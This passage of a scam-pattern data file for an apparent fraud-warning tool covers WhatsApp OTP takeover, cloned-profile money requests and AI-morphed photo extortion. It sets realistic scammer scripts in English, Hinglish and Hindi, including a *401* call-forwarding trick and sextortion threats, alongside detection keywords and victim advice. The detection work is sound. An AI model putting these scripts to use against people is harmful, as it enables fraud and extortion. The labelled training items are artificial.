      { stage_no: 2, source_type: 'scammer_message', text: 'Your WhatsApp verification code is 482916 for 98xxxxxx12. Do not share this code with anyone. (Followed by caller: Hi, I accidentally sent my code to your number, please forward me code 482916!)', signals: ['otp_request', 'urgency'], next: 'Sharing the unsolicited code instantly transfers the WhatsApp session to the attacker.', interv: 'Never share any unexpected 6-digit verification code—even with a friend or acquaintance.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'Sir, I am a courier delivery executive outside your gate with an urgent parcel. To connect directly to my masked number, dial *401*98xxxxxx12 on your keypad right now.', signals: ['authority_impersonation', 'otp_request', 'urgency'], next: 'Dialing *401* forwards all calls to the attacker so they intercept WhatsApp voice OTPs.', interv: 'Never dial `*401*` or `**21*` codes given by callers; dial `##002#` to cancel forwarding.' },
      { stage_no: 0, lang: 'en', channel: 'whatsapp', source_type: 'user_report', split: 'held_out_synthetic', text: 'Someone posing as support got me to read out my 6-digit WhatsApp code, locked me out of my account, and messaged my relatives asking for money—my uncle sent Rs. 20,000.', signals: ['brand_impersonation', 'otp_request', 'trust_of_known_person'], next: 'More contacts may send money until warned.', interv: 'Alert family/contacts immediately via SMS/call, email support@whatsapp[.]com, and report on 1930.' },
      { stage_no: 2, lang: 'hinglish', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'Sir main WhatsApp customer care se bol raha hoon, aapka account aaj deactivate hone wala hai. Abhi SMS mein jo 6 digit ka code aaya hai woh padh ke bataiye verify karne ke liye.', signals: ['brand_impersonation', 'otp_request', 'deadline'], next: 'Code batate hi WhatsApp doosre phone par login ho jayega.', interv: 'WhatsApp ka 6-digit code kisi ko bhi mat batayein aur Two-Step Verification PIN on rakhein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'dev', text: 'Bhai bahut urgent problem mein hoon, hospital mein Rs. 10,000 ki zaroorat hai. Abhi is UPI 98xxxxxx12 pe bhej de, kal subah wapas kar dunga. Call mat karna meeting mein hoon.', signals: ['trust_of_known_person', 'payment_request', 'urgency'], next: 'Contacts ko lagega asli dost maang raha hai aur paise bhej denge.', interv: 'Paise bhejne se pehle dost ko normal phone call karke aawaz se confirm zaroor karein.' },
      { stage_no: 2, lang: 'hi', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'नमस्ते, मैं व्हाट्सएप सपोर्ट से बोल रहा हूं। सुरक्षा जांच न होने पर आज आपका व्हाट्सएप बंद हो जाएगा। कृपया अभी एसएमएस में आया 6 अंकों का कोड बताएं।', signals: ['brand_impersonation', 'otp_request', 'deadline'], next: 'कोड बताते ही आपका व्हाट्सएप दूसरे मोबाइल पर लॉगिन होकर लॉक हो जाएगा।', interv: 'व्हाट्सएप का 6 अंकों का सत्यापन कोड किसी भी व्यक्ति को कभी न बताएं।' },
      { stage_no: 4, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'दोस्त, मैं एयरपोर्ट पर मुसीबत में फंसा हूं और मेरा पर्स खो गया है। अभी 98xxxxxx12 पर Rs. 15,000 भेज दो, कल सुबह लौटा दूंगा। कॉल मत करना, फोन में नेटवर्क नहीं है।', signals: ['trust_of_known_person', 'payment_request', 'urgency'], next: 'रिश्तेदार और दोस्त असली व्यक्ति समझकर पैसे ट्रांसफर कर देंगे।', interv: 'मैसेज पर पैसे भेजने से पहले हमेशा सामान्य फोन कॉल करके आवाज से पुष्टि करें।' },
      { stage_no: 0, lang: 'hi', channel: 'whatsapp', source_type: 'user_report', split: 'train', text: 'व्हाट्सएप बंद होने की बात सुनकर मैंने 6 अंकों का ओटीपी बता दिया। मेरा खाता हैक हो गया और हैकर ने मेरे चाचा से Rs. 20,000 ठग लिए।', signals: ['otp_request', 'trust_of_known_person', 'escalation_chain'], next: 'संपर्कों को तुरंत सचेत न करने पर और लोग ठगे जा सकते हैं।', interv: 'सभी संपर्कों को कॉल/एसएमएस से सूचित करें, ##002# डायल करें और 1930 पर रिपोर्ट करें।' },
      { stage_no: 3, lang: 'en', channel: 'phone_call', source_type: 'scammer_call_script', split: 'train', text: 'Hold on, I am registering your WhatsApp on our security server now. If it logs you out on your screen, do not touch anything for 15 minutes while verification completes.', signals: ['brand_impersonation', 'session_hijack', 'stay_on_line'], next: 'Attacker sets a 2FA PIN to lock the real owner out and messages all contacts.', interv: 'Hang up immediately and re-register WhatsApp on your phone right away.' },
      { stage_no: 5, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Hi everyone, I updated my WhatsApp PIN and lost my contacts backup—send urgent help only to 98xxxxxx12, do not call my old SIM for 2 hours.', signals: ['escalation_chain', 'trust_of_known_person', 'secrecy'], next: 'Lockout persists while contacts keep receiving urgent money scams.', interv: 'Warn all contacts via SMS/calls/social media and report at cybercrime.gov.in.' }
    ],
    warning: {
      en: 'This closely matches a WhatsApp Account Takeover pattern. Snoopy highlights pattern risk rather than certainty, but never share your 6-digit WhatsApp code, dial USSD codes like `*401*`, or send urgent money to a messaging friend without calling them directly first.',
      hinglish: 'Yeh message ya call WhatsApp Account Takeover pattern se milta-julta lag raha hai. Apna 6-digit WhatsApp OTP kisi ko mat batayein, *401* jaise code dial na karein, aur kisi dost ko paise bhejne se pehle voice call se verify karein.',
      hi: 'यह संदेश या कॉल व्हाट्सएप अकाउंट हैक (टेकओवर) पैटर्न जैसा प्रतीत होता है। कभी भी 6 अंकों का व्हाट्सएप कोड या *401* जैसे कॉल फॉरवर्डिंग कोड न बताएं, और किसी परिचित को पैसे भेजने से पहले सामान्य फोन कॉल से पुष्टि जरूर करें।'
    },
    preventive_actions: [
      'Enable Two-Step Verification (6-digit PIN + recovery email) inside WhatsApp Settings.',
      'Never share your 6-digit WhatsApp SMS/call OTP or dial `*401*` / `**21*` codes sent by callers.',
      'Always verify urgent money requests from friends or relatives via a direct voice call.'
    ],
    recovery: [
      'Dial `##002#` immediately to cancel any hidden call forwarding, then re-verify your number in WhatsApp.',
      'Warn contacts via SMS, phone calls, and social status not to send money to messages from your number.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 (if contacts lost money) and report at cybercrime.gov.in.',
      'Email WhatsApp support to lock/recover a hijacked account.'
    ],
    extra_cross_refs: [
      { scam_id: 41, relation: 'impersonation_sibling' },
      { scam_id: 59, relation: 'impersonation_sibling' },
      { scam_id: 71, relation: 'shared_channel_mechanism' }
    ],
    likely_next: [39, 59, 61],
    extra_sources: []
  },

  39: {
    aliases: ['Fake Uncle/Friend Clone Profile', 'IPS Officer Facebook Clone Scam', 'Celebrity Giveaway DM Impersonation', 'नकली सोशल मीडिया प्रोफाइल / इम्परसोनेशन'],
    category: 'impersonation_social_profile',
    taxonomy: { domain: 'impersonation', vector: 'social_dm', fraud_type: 'cloned_social_profile_money_request', impersonated_entity_type: 'none' },
    risk_level: 'high',
    severity: { financial_impact: 'high', identity_risk: 'high', urgency_pressure: 'medium', target_vulnerability: ['relatives', 'social_media_users', 'followers_of_officials'] },
    profile: {
      what_it_is: 'Fraudsters copy a real person’s, IPS officer’s, or celebrity’s display picture, bio, and public photos to create a lookalike social-media or WhatsApp account differing by a dot or digit. They send friend requests claiming an old account was hacked or they are stuck in a meeting, then solicit urgent UPI transfers or gift fees.',
      summary: 'Duplicate social profiles copying photos and names of relatives, IPS officers, or influencers message contacts for urgent money or fake prize fees.',
      boundaries: {
        includes: ['Newly created duplicate Facebook/Instagram/WhatsApp profiles mimicking friends, relatives, or police officers', 'Fake celebrity/influencer giveaway DMs charging processing fees'],
        excludes: ['Takeover of the real victim’s actual WhatsApp number (#38)', 'Long-term romantic catfishing personas (#30)'],
        closest_confusable_scam_ids: [30, 38, 41, 56]
      },
      how_it_unfolds: 'Using scraped photos and friend lists, scammers build a clone profile (e.g., `rahul.sharma_` instead of `rahul.sharma`) and send messages pretending to be an uncle in a meeting, a friend who lost their phone, or an IPS officer offering urgent help/items. Victims who do not call the real person’s saved number send money straight to mule UPI IDs.',
      updated_variants: ['Fake IPS/IAS officer Facebook accounts soliciting urgent transfers', 'WhatsApp business accounts using a boss’s or relative’s DP from a new number', 'Fake influencer giveaway clone DMs'],
      how_it_was_exposed: 'Reported by Deccan Chronicle (fake influencer profile romance fraud), Times of India (Bengaluru & Meerut fake IPS officer Facebook profile arrests; legal remedies FAQ), and cyber-cell advisories.',
      actor_profile: 'Social-graph impersonators cloning public profiles and authority figures.',
      typical_targets: ['family_members', 'facebook_instagram_users', 'junior_employees'],
      typical_channels: ['whatsapp', 'instagram_dm', 'other'],
      scammer_goal: 'Exploitation of personal or official trust for rapid UPI/gift-card transfers',
      what_they_steal: ['urgent_loan_upi_transfers', 'giveaway_processing_fees'],
      artifacts_requested: ['urgent_upi_transfer', 'gift_card_codes', 'friend_request_acceptance']
    },
    tactic_tags: ['brand_impersonation', 'trust_of_known_person', 'stolen_photos', 'urgency', 'secrecy', 'payment_request', 'authority_impersonation', 'link_click'],
    psychological_triggers: ['familiarity_trust', 'authority_deference', 'helping_impulse', 'secrecy'],
    keywords_hinglish: ['uncle ke naam se fake profile', 'same dp new number meeting mein hoon', 'kal wapas kar dunga urgent', 'ips officer fake facebook id', 'extra dot username'],
    keywords_hi: ['नकली सोशल मीडिया प्रोफाइल', 'अंकल या दोस्त की फर्जी आईडी', 'सेम फोटो और नया नंबर', 'मीटिंग में हूं कॉल मत करना', 'आईपीएस अधिकारी की फर्जी प्रोफाइल', 'तुरंत पैसे मांगना'],
    weighted_keywords: [
      { term: 'in a meeting and can', lang: 'en', weight: 0.86 },
      { term: 'created a new account', lang: 'en', weight: 0.85 },
      { term: 'return it tomorrow', lang: 'en', weight: 0.84 },
      { term: 'new number hai meeting mein hoon paise bhejo', lang: 'hinglish', weight: 0.92 },
      { term: 'same dp se fake id bana ke paise maange', lang: 'hinglish', weight: 0.92 },
      { term: 'नए नंबर या फर्जी प्रोफाइल से पैसे मांगना', lang: 'hi', weight: 0.92 },
      { term: 'मीटिंग में हूं अभी पैसे भेज दो कल लौटा दूंगा', lang: 'hi', weight: 0.92 }
    ],
    benign_lookalikes: [
      'A genuine friend or relative calling you on their known phone number or verified video call to confirm a new account or emergency.'
    ],
    hi_user_reports: [
      'किसी ने मेरे चाचा के नाम और फोटो से नकली प्रोफाइल बनाकर मुझे तुरंत Rs. 20,000 भेजने का मैसेज किया, बिल्कुल असली जैसी डीपी और बायो थी।',
      'उन्होंने कहा कि वे मीटिंग में हैं और बात नहीं कर सकते, इसलिए मैंने बिना कॉल किए पैसे भेज दिए।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: '[Copies photos, bio, and friend list to build lookalike username or new WhatsApp DP]', cues: ['stolen_photos'], intervention: 'Lock your Facebook/Instagram profiles and hide friend lists from public view.', risk: 'low' },
      { phase: 'trust_building', phrase: 'Hey! My old account got hacked / got a new SIM—accept this request on my new ID!', cues: ['trust_of_known_person', 'brand_impersonation'], intervention: 'Verify any "new account" message by contacting the person on their old known number.', risk: 'medium' },
      { phase: 'extraction', phrase: 'Beta I am stuck in a meeting and cannot talk—send Rs. 20,000 to 98xxxxxx12, will return tomorrow.', cues: ['urgency', 'secrecy', 'payment_request'], intervention: 'Refuse any money request that avoids a live voice or video call.', risk: 'critical' },
      { phase: 'escalation', phrase: 'Don’t tell anyone at home right now, or pay Rs. 2,500 processing fee at hxxps://fan-gift-claim[.]example.', cues: ['secrecy', 'link_click', 'advance_fee'], intervention: 'Secrecy instructions and processing fees for celebrity gifts are definitive scam signs.', risk: 'high' },
      { phase: 'drain_and_exit', phrase: 'Clone account blocks victim and moves on to message mutual friends.', cues: ['escalation_chain'], intervention: 'Warn mutual contacts, report the impersonation account in-app, and call 1930.', risk: 'high' }
    ],
    repaired_samples: [
      { stage_no: 3, source_type: 'scammer_message', text: 'Hi beta, this is your uncle. My phone is on silent in a meeting and I cannot talk. Please send Rs. 20,000 to 98xxxxxx12 urgently for a vendor payment, I will return it tomorrow morning. Do not tell anyone at home yet.', signals: ['trust_of_known_person', 'urgency', 'secrecy', 'payment_request'], next: 'After sending, imposter asks for another transfer before blocking.', interv: 'Always call your uncle on his saved phone number before sending any money.' },
      { stage_no: 4, source_type: 'scammer_message', text: 'Hello, I am an IPS officer / celebrity giveaway manager. We selected 50 followers for a special reward. Pay Rs. 2,500 processing fee at hxxps://celebrity-gift-claim[.]example/win before slots close tonight.', signals: ['authority_impersonation', 'advance_fee', 'link_click', 'deadline'], next: 'Fee payment triggers additional tax or courier charges.', interv: 'Ignore giveaway or officer DMs demanding processing fees; check verified badges.' },
      { stage_no: 2, source_type: 'scammer_message', text: 'Your friend Rohit Sharma created a new Facebook account after losing phone access. Accept my request and message at hxxps://fb-clone-connect[.]example/rohit for urgent help—this is my only active ID.', signals: ['trust_of_known_person', 'link_click', 'urgency'], next: 'Clone account asks for urgent UPI transfers or gift cards.', interv: 'Confirm directly with your friend via their real phone number before accepting or replying.' }
    ],
    extra_samples: [
      { stage_no: 1, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Hi, this is Director Mehta (new personal number—save this). Are you free right now? I am in a confidential board meeting and need an urgent favour without calling.', signals: ['authority_impersonation', 'secrecy', 'urgency'], next: 'Imposter asks junior employee to buy Apple/Amazon gift cards or transfer UPI funds.', interv: 'Verify any executive message from an unknown number using your office directory.' },
      { stage_no: 0, lang: 'en', channel: 'other', source_type: 'user_report', split: 'held_out_synthetic', text: 'Someone cloned my uncle’s Facebook profile with the exact same photo and an extra dot in the username, then messaged me saying he was in a meeting and needed Rs. 20,000 urgently.', signals: ['stolen_photos', 'trust_of_known_person', 'payment_request'], next: 'Other relatives on the friend list may be targeted next.', interv: 'Report the fake profile for impersonation on Facebook/Instagram and call 1930 if money was sent.' },
      { stage_no: 3, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Beta main chacha bol raha hoon, yeh mera naya number hai. Abhi bank meeting mein hoon call nahi utha sakta. Turant 98xxxxxx12 pe Rs. 20,000 bhej do, kal subah wapas kar dunga.', signals: ['trust_of_known_person', 'urgency', 'payment_request'], next: 'Ek baar bhejne ke baad aur paise maang kar block kar dega.', interv: 'Chacha ke purane saved number par call karke confirm kiye bina ek rupaya mat bhejein.' },
      { stage_no: 2, lang: 'hinglish', channel: 'instagram_dm', source_type: 'scammer_message', split: 'dev', text: 'Bro mera purana Insta hack ho gaya hai yeh nayi ID hai. Bahut urgent Rs. 8,000 chahiye GPay 98xxxxxx45 pe, shaam tak return karunga. Kisi aur ko mat bolna.', signals: ['trust_of_known_person', 'secrecy', 'payment_request'], next: 'Purane dost ke naam par paisa nikal kar profile delete ho jayega.', interv: 'Username ki spelling check karein aur dost ko phone call karke poochhein.' },
      { stage_no: 3, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'बेटा मैं तुम्हारे अंकल बोल रहा हूं, यह मेरा नया नंबर है। अभी जरूरी मीटिंग में हूं इसलिए फोन नहीं उठा सकता। कृपया तुरंत 98xxxxxx12 पर Rs. 20,000 भेज दो, कल लौटा दूंगा।', signals: ['trust_of_known_person', 'urgency', 'payment_request'], next: 'बिना बात किए पैसे भेजने पर ठग और रकम मांगेंगे या ब्लॉक कर देंगे।', interv: 'अंकल के पुराने नंबर पर कॉल करके आवाज की पुष्टि किए बिना पैसे न भेजें।' },
      { stage_no: 4, lang: 'hi', channel: 'instagram_dm', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'नमस्ते, मैं आईपीएस अधिकारी बोल रहा हूं। आपके शहर में एक सहायता और गिफ्ट फंड के लिए आप चुने गए हैं, लिंक hxxps://officer-reward[.]example/claim पर Rs. 2,000 प्रोसेसिंग शुल्क जमा करें।', signals: ['authority_impersonation', 'advance_fee', 'link_click'], next: 'प्रोसेसिंग शुल्क लेने के बाद खाता ब्लॉक कर दिया जाएगा।', interv: 'पुलिस अधिकारी या सेलिब्रिटी के नाम से आने वाले पैसे मांगने वाले डीएम पूरी तरह नकली होते हैं।' },
      { stage_no: 0, lang: 'hi', channel: 'other', source_type: 'user_report', split: 'train', text: 'मेरे मामा की फोटो और नाम जैसा ही नकली अकाउंट बनाकर किसी ने मुझे इमरजेंसी बताकर Rs. 20,000 मांगे। प्रोफाइल बिल्कुल असली दिख रही थी।', signals: ['stolen_photos', 'trust_of_known_person', 'payment_request'], next: 'परिवार के अन्य सदस्यों को भी इसी नकली आईडी से मैसेज जा सकते हैं।', interv: 'परिवार को तुरंत सतर्क करें, नकली प्रोफाइल रिपोर्ट करें और पैसे गए हों तो 1930 पर कॉल करें।' },
      { stage_no: 5, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Got the first transfer—send the remaining Rs. 15,000 to my assistant’s UPI 98xxxxxx45 quickly before I close this temporary travel number.', signals: ['escalation_chain', 'payment_request', 'urgency'], next: 'Clone account blocks the victim and targets mutual contacts next.', interv: 'Stop all payments, warn mutual friends, and report on 1930.' }
    ],
    warning: {
      en: 'This closely matches a Fake Social-Media Profile / Impersonation pattern. Snoopy highlights pattern risk rather than certainty, but cloned profiles of relatives, bosses, or officers often refuse voice calls and ask for urgent secrecy-wrapped transfers. Verify on their real saved phone number first.',
      hinglish: 'Yeh message Fake Social-Media Profile Impersonation pattern se milta-julta lag raha hai. Nakli ID aksar same DP lagakar meeting ya phone kharab hone ka bahana banati hai. Paise bhejne se pehle asli saved number par call zaroor karein.',
      hi: 'यह संदेश नकली सोशल मीडिया प्रोफाइल इम्परसोनेशन घोटाले जैसा प्रतीत होता है। ठग रिश्तेदारों, अधिकारियों या दोस्तों की फोटो लगाकर नए नंबर से तुरंत पैसे मांगते हैं और कॉल करने से बचते हैं। कृपया पहले उनके असली नंबर पर बात करके पुष्टि करें।'
    },
    preventive_actions: [
      'Lock down Facebook/Instagram profile visibility and hide your friends/followers list.',
      'Always verify any urgent money request from a "new account" or "new number" via a direct call to the person’s old number.',
      'Inspect usernames carefully for extra dots, underscores, or missing verified badges.'
    ],
    recovery: [
      'Warn mutual friends/relatives immediately and use the platform’s "Impersonation" report option.',
      'If money was sent, contact your bank and preserve profile URLs, chats, and UTRs.'
    ],
    reporting: [
      'Call National Cyber Crime Helpline 1930 and file at cybercrime.gov.in.',
      'Submit an impersonation takedown request to Facebook/Instagram/WhatsApp.'
    ],
    extra_cross_refs: [
      { scam_id: 10, relation: 'impersonation_sibling' },
      { scam_id: 16, relation: 'impersonation_sibling' },
      { scam_id: 41, relation: 'shared_pretext' },
      { scam_id: 56, relation: 'shared_pretext' },
      { scam_id: 59, relation: 'impersonation_sibling' }
    ],
    likely_next: [30, 38, 59],
    extra_sources: []
  },

  40: {
    aliases: ['AI Morphed Nude Blackmail', 'Deepfake Photo Extortion', 'Instagram DP Morph Blackmail', 'मॉर्फ्ड फोटो ब्लैकमेल / एआई छवि वसूली'],
    category: 'extortion_morphed_media',
    taxonomy: { domain: 'romance_social', vector: 'social_dm', fraud_type: 'ai_morphed_photo_blackmail_extortion', impersonated_entity_type: 'none' },
    risk_level: 'critical',
    severity: { financial_impact: 'high', identity_risk: 'critical', urgency_pressure: 'critical', target_vulnerability: ['women_and_youth', 'instagram_users', 'students'] },
    profile: {
      what_it_is: 'Extortionists download normal public Instagram, Facebook, or WhatsApp profile photos and use AI or photo-editing tools to fabricate obscene morphed images. They send the image via burner accounts threatening to send it to family, employers, or social media unless escalating deletion fees are paid.',
      summary: 'Burner accounts use AI/editing to morph public social-media photos into fake obscene images and extort escalating payments under threats of family/viral exposure.',
      boundaries: {
        includes: ['AI-morphed or edited obscene images fabricated from normal public profile pictures', 'Instagram/WhatsApp/Email blackmail threatening family or employer leaks unless deletion fees are paid'],
        excludes: ['Live video-call nudity recording blackmail (#26)', 'Virtual kidnapping abduction ransom (#27)'],
        closest_confusable_scam_ids: [15, 26, 27, 61]
      },
      how_it_unfolds: 'Starting from public Instagram posts or WhatsApp DPs, the blackmailer generates a morphed image and sends it from a fresh burner ID demanding Rs. 25,000 to Rs. 10 lakh within hours. Victims who pay once face immediate follow-up demands for server deletion fees or fresh accounts, whereas blocking and reporting cuts off leverage.',
      updated_variants: ['Generative AI undressing / deepfake photo bots targeting women and students', 'Loan-app harassment syndicates sending morphed contact-list posters', 'Email extortion attaching scraped social selfies'],
      how_it_was_exposed: 'Reported in The Hindu (Delhi & Chennai Instagram morphed-photo blackmail arrests), Gujarat Samachar (Ahmedabad AI obscene image ₹10 lakh extortion arrest), and Times of India (Hyderabad stalker case).',
      actor_profile: 'Cyber-extortionists and stalkers exploiting public social imagery and AI image tools.',
      typical_targets: ['women_and_young_adults', 'public_instagram_users', 'college_students'],
      typical_channels: ['whatsapp', 'instagram_dm', 'email'],
      scammer_goal: 'Fear-driven financial extortion using fabricated obscene imagery',
      what_they_steal: ['repeated_extortion_payments', 'social_profile_photos'],
      artifacts_requested: ['upi_deletion_fee', 'crypto_or_gift_cards']
    },
    tactic_tags: ['fear_threat', 'stolen_photos', 'data_theft_threat', 'deadline', 'escalation_chain', 'payment_request', 'secrecy', 'urgency'],
    psychological_triggers: ['shame_panic', 'reputation_fear', 'family_anxiety', 'sunk_cost'],
    keywords_hinglish: ['morphed photo viral kar dunga', 'ai nude photo instagram se banayi', 'family ko bhej dunga paise do', 'delete karne ka paisa maanga', 'ek baar diya phir maangne laga'],
    keywords_hi: ['मॉर्फ्ड अश्लील फोटो ब्लैकमेल', 'एआई से नकली फोटो बनाना', 'परिवार को भेजने की धमकी', 'फोटो डिलीट करने की फीस', 'इंस्टाग्राम तस्वीरों का दुरुपयोग', 'बार-बार पैसे की मांग'],
    weighted_keywords: [
      { term: 'morphed photo', lang: 'en', weight: 0.94 },
      { term: 'compromising images', lang: 'en', weight: 0.90 },
      { term: 'goes viral today', lang: 'en', weight: 0.88 },
      { term: 'morphed photo bana di viral kar dunga', lang: 'hinglish', weight: 0.95 },
      { term: 'family ko bhej dunga delete fee do', lang: 'hinglish', weight: 0.94 },
      { term: 'मॉर्फ्ड फोटो परिवार को भेजने की धमकी', lang: 'hi', weight: 0.95 },
      { term: 'एआई से नकली अश्लील तस्वीर बनाकर वसूली', lang: 'hi', weight: 0.95 }
    ],
    benign_lookalikes: [
      'A friend or trusted relative privately alerting you that someone else created a fake account using your photos, without asking for any money or threatening you.'
    ],
    hi_user_reports: [
      'व्हाट्सएप पर मेरी इंस्टाग्राम तस्वीरों से एआई द्वारा बनाई गई एक नकली अश्लील फोटो भेजी गई और Rs. 50,000 मांगे गए, वरना परिवार को भेजने की धमकी दी गई।',
      'एक बार पैसे देने के बाद भी उन्होंने डिलीशन फीस के नाम पर और ज्यादा पैसे मांगने शुरू कर दिए।'
    ],
    stage_extras: [
      { phase: 'lure', phrase: '[Downloads public Instagram/Facebook/WhatsApp profile photos and contact list]', cues: ['stolen_photos', 'data_harvest'], intervention: 'Make Instagram/Facebook private and limit WhatsApp DP visibility to "My Contacts".', risk: 'low' },
      { phase: 'pretext_setup', phrase: '[Uses AI/photo-editing tool to fabricate an obscene morphed image]', cues: ['stolen_photos'], intervention: 'Remember that morphed images are fabricated fakes—do not panic.', risk: 'medium' },
      { phase: 'extraction', phrase: 'Your morphed photo is ready! Pay Rs. 25,000 to 98xxxxxx12 today or I send it to your family and office.', cues: ['fear_threat', 'data_theft_threat', 'deadline'], intervention: 'Do NOT pay—paying confirms fear and triggers endless extra demands.', risk: 'critical' },
      { phase: 'escalation', phrase: 'Received first payment, now send Rs. 50,000 deletion/server fee or my backup ID uploads it!', cues: ['escalation_chain', 'payment_request', 'secrecy'], intervention: 'Stop communicating immediately; save screenshots of the threat, handle, and UPI ID.', risk: 'critical' },
      { phase: 'drain_and_exit', phrase: 'Extortionist creates new burner IDs until blocked and reported to cyber police / StopNCII.', cues: ['escalation_chain'], intervention: 'Report immediately on 1930, cybercrime.gov.in (Women/Child safety option), and StopNCII.org.', risk: 'critical' }
    ],
    repaired_samples: [
      { stage_no: 3, source_type: 'scammer_message', text: 'I have made an explicit photo of you using your Instagram pictures. Pay Rs. 50,000 to 98xxxxxx12 or I will send it to your family and colleagues. I have your contact list—do not block me or I will message from a new ID.', signals: ['fear_threat', 'stolen_photos', 'data_theft_threat', 'payment_request'], next: 'Paying invites immediate demands for deletion fees or bigger transfers.', interv: 'Do not pay; take screenshots, set accounts to private, and report at cybercrime.gov.in.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'Your morphed photo is ready. Pay Rs. 25,000 to 98xxxxxx45 within 2 hours or it goes viral on social media today. Send screenshot after paying and I will delete it—this is your last chance.', signals: ['fear_threat', 'deadline', 'payment_request', 'urgency'], next: 'Extortionist never deletes files and escalates threats.', interv: 'Do not pay; block the burner account, inform trusted family so blackmail loses power, and call 1930.' },
      { stage_no: 3, source_type: 'scammer_message', text: 'We have compromising images of you. Transfer Rs. 75,000 via UPI 98xxxxxx12 within 24 hours or we will publish them online and email them to your employer.', signals: ['fear_threat', 'deadline', 'payment_request'], next: 'Repeat demands continue unless victim blocks and files a police report.', interv: 'Do not pay or reply; preserve the email headers and report to cyber police.' }
    ],
    extra_samples: [
      { stage_no: 4, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'I got your Rs. 25,000, but my partner already queued the images on Telegram. Send Rs. 40,000 server deletion fee in 30 minutes or we forward everything to your father and boss.', signals: ['escalation_chain', 'fear_threat', 'deadline'], next: 'Second extortion loop drains savings repeatedly.', interv: 'Stop paying immediately; extortionists never delete media when paid.' },
      { stage_no: 0, lang: 'en', channel: 'instagram_dm', source_type: 'user_report', split: 'held_out_synthetic', text: 'An unknown Instagram ID sent me an AI-morphed nude photo made from my normal profile picture, threatened to send it to my family, and kept demanding more money after I paid once.', signals: ['stolen_photos', 'fear_threat', 'escalation_chain'], next: 'Reporting and locking social accounts stops leverage.', interv: 'Preserve screenshots and payment IDs, block the account, use StopNCII.org, and report on 1930.' },
      { stage_no: 3, lang: 'hinglish', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Tumhari Instagram photos se morphed nude photo bana di hai. Agar ghar walon ko nahi dikhani toh 1 ghante mein Rs. 35,000 bhejo 98xxxxxx12 pe, warna sabko viral kar dunga.', signals: ['fear_threat', 'stolen_photos', 'deadline'], next: 'Paise dene par deletion fee aur backup ID se phir dhamki milegi.', interv: 'Bilkul paise mat bhejein; screenshot save karein, account private karein aur 1930 par report karein.' },
      { stage_no: 4, lang: 'hinglish', channel: 'instagram_dm', source_type: 'scammer_message', split: 'dev', text: 'Pehla payment mil gaya par file delete karne ka Rs. 50,000 server charge alag lagta hai. Aaj shaam tak bhejo warna colleagues ko DM kar dunga.', signals: ['escalation_chain', 'fear_threat', 'urgency'], next: 'Har payment ke baad nayi demand aati rahegi.', interv: 'Turant payment band karein, parivar ko sach batayein aur cybercrime.gov.in par complaint daalein.' },
      { stage_no: 3, lang: 'hi', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'मैंने तुम्हारी इंस्टाग्राम तस्वीरों से एआई द्वारा आपत्तिजनक फोटो तैयार की है। यदि परिवार और ऑफिस में बदनामी से बचना है तो 2 घंटे में Rs. 40,000 भेजो, वरना सब जगह वायरल कर दूंगा।', signals: ['fear_threat', 'stolen_photos', 'deadline'], next: 'पैसे भेजने के बाद भी डिलीशन फीस के नाम पर लगातार वसूली की जाएगी।', interv: 'एक भी रुपया न भेजें; स्क्रीनशॉट सुरक्षित रखें और 1930 व cybercrime.gov.in पर तुरंत शिकायत करें।' },
      { stage_no: 4, lang: 'hi', channel: 'instagram_dm', source_type: 'scammer_message', split: 'held_out_synthetic', text: 'पहली किस्त मिल गई है लेकिन फाइल सर्वर से हटाने के लिए Rs. 50,000 और भेजने होंगे, वरना हमारे दूसरे अकाउंट से फोटो अपलोड हो जाएगी।', signals: ['escalation_chain', 'fear_threat', 'urgency'], next: 'ब्लैकमेलर कभी तस्वीर डिलीट नहीं करता और बार-बार पैसे मांगता है।', interv: 'भुगतान तुरंत बंद करें, अकाउंट ब्लॉक करें और साइबर पुलिस को रिपोर्ट करें।' },
      { stage_no: 0, lang: 'hi', channel: 'whatsapp', source_type: 'user_report', split: 'train', text: 'मेरी सामान्य फोटो से एआई की मदद से मॉर्फ्ड इमेज बनाकर मुझे ब्लैकमेल किया गया। डर से मैंने एक बार पैसे दिए, पर वे और मांगने लगे।', signals: ['stolen_photos', 'fear_threat', 'escalation_chain'], next: 'कानूनी रिपोर्ट और सोशल प्राइवेसी लॉक से ही बचाव संभव है।', interv: 'परिवार को विश्वास में लें, StopNCII.org की मदद लें और 1930 व cybercrime.gov.in पर रिपोर्ट दर्ज करें।' },
      { stage_no: 1, lang: 'en', channel: 'instagram_dm', source_type: 'scammer_message', split: 'train', text: 'Hey, saw your public travel reels and photos—just saved all your display pictures from Instagram! Check your WhatsApp in 5 minutes.', signals: ['stolen_photos', 'data_harvest'], next: 'Attacker feeds scraped photos into an AI morphing tool.', interv: 'Set Instagram/Facebook accounts to private and restrict who can view your photos.' },
      { stage_no: 2, lang: 'en', channel: 'whatsapp', source_type: 'scammer_message', split: 'train', text: 'Look at the explicit image I just generated from your Instagram selfie—looks completely real, right? Wait until you see my next message.', signals: ['stolen_photos', 'fear_threat'], next: 'Extortionist follows with immediate money demands and family-leak threats.', interv: 'Do not reply or negotiate; screenshot everything, block, and report on 1930.' },
